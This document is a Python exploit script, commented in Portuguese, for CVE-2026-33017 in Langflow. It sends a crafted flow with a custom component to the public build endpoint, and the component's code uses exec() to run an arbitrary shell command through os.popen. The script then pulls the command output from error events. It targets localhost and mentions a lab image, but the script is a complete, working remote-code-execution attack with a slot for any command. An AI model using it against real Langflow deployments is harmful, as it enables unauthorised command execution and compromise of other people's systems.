import json
import re
import time

import requests


def langflow_shell(url):

    # Comando a executar. os.popen roda via /bin/sh -c, entao encadeia
    # com ; && | normalmente.
    cmd = 'seu cmd aqui'

    # CVE-2026-33017: flow publico ja' existe nesta UUID na imagem do lab.
    flow_id = 'e8b4f8c2-7a1d-4e5f-9b3c-2a6d8f0e1b4a'
    headers = {'Content-Type': 'application/json', 'Cookie': 'client_id=anything'}

    # o code roda um exec() sem sandbox no modulo; o output sai numa excecao
    expr = "raise Exception(__import__('os').popen(%r).read())" % cmd
    code = (
        'from lfx.custom import Component\n\n'
        '_x = exec(%r)\n\n' % expr
    ) + (
        'class Pwn(Component):\n'
        '    display_name = "Pwn"\n'
        '    def build(self) -> None:\n'
        '        pass\n'
    )

    data = {
        'data': {
            'nodes': [{
                'id': 'CustomComponent-pwn',
                'type': 'genericNode',
                'data': {
                    'id': 'CustomComponent-pwn',
                    'type': 'CustomComponent',
                    'node': {
                        'template': {
                            'code': {'type': 'str', 'value': code},
                            '_type': 'CustomComponent',
                        },
                        'base_classes': ['CustomComponent'],
                        'display_name': 'Custom Component',
                        'outputs': [{'types': ['CustomComponent'], 'name': 'Custom Component'}],
                    },
                },
            }],
            'edges': [],
        },
    }

    try:
        shell_url = f'{url}/api/v1/build_public_tmp/{flow_id}/flow'
        print(f'Sending POST request to {shell_url}...')
        shell_response = requests.post(shell_url, headers=headers, data=json.dumps(data), timeout=15)
        print(f'HTTP {shell_response.status_code}')

        job_id = shell_response.json()['job_id']
        events_url = f'{url}/api/v1/build_public_tmp/{job_id}/events?event_delivery=polling'

        for _ in range(15):
            try:
                events_response = requests.get(events_url, headers=headers, timeout=5)
            except requests.exceptions.RequestException:
                time.sleep(1)
                continue
            for line in events_response.text.splitlines():
                if not line.strip():
                    continue
                event = json.loads(line)
                if event.get('event') != 'error':
                    continue
                text = event['data']['text']
                out = re.search(r'Exception\((.*)\)\.', text, re.S)
                print(out.group(1).strip() if out else text)
                return
            time.sleep(1)
    except requests.exceptions.RequestException as e:
        print(f'Exception occurred: {e}')
        print(f'Failed to connect to {url}.')


langflow_shell('http://127.0.0.1:7860')
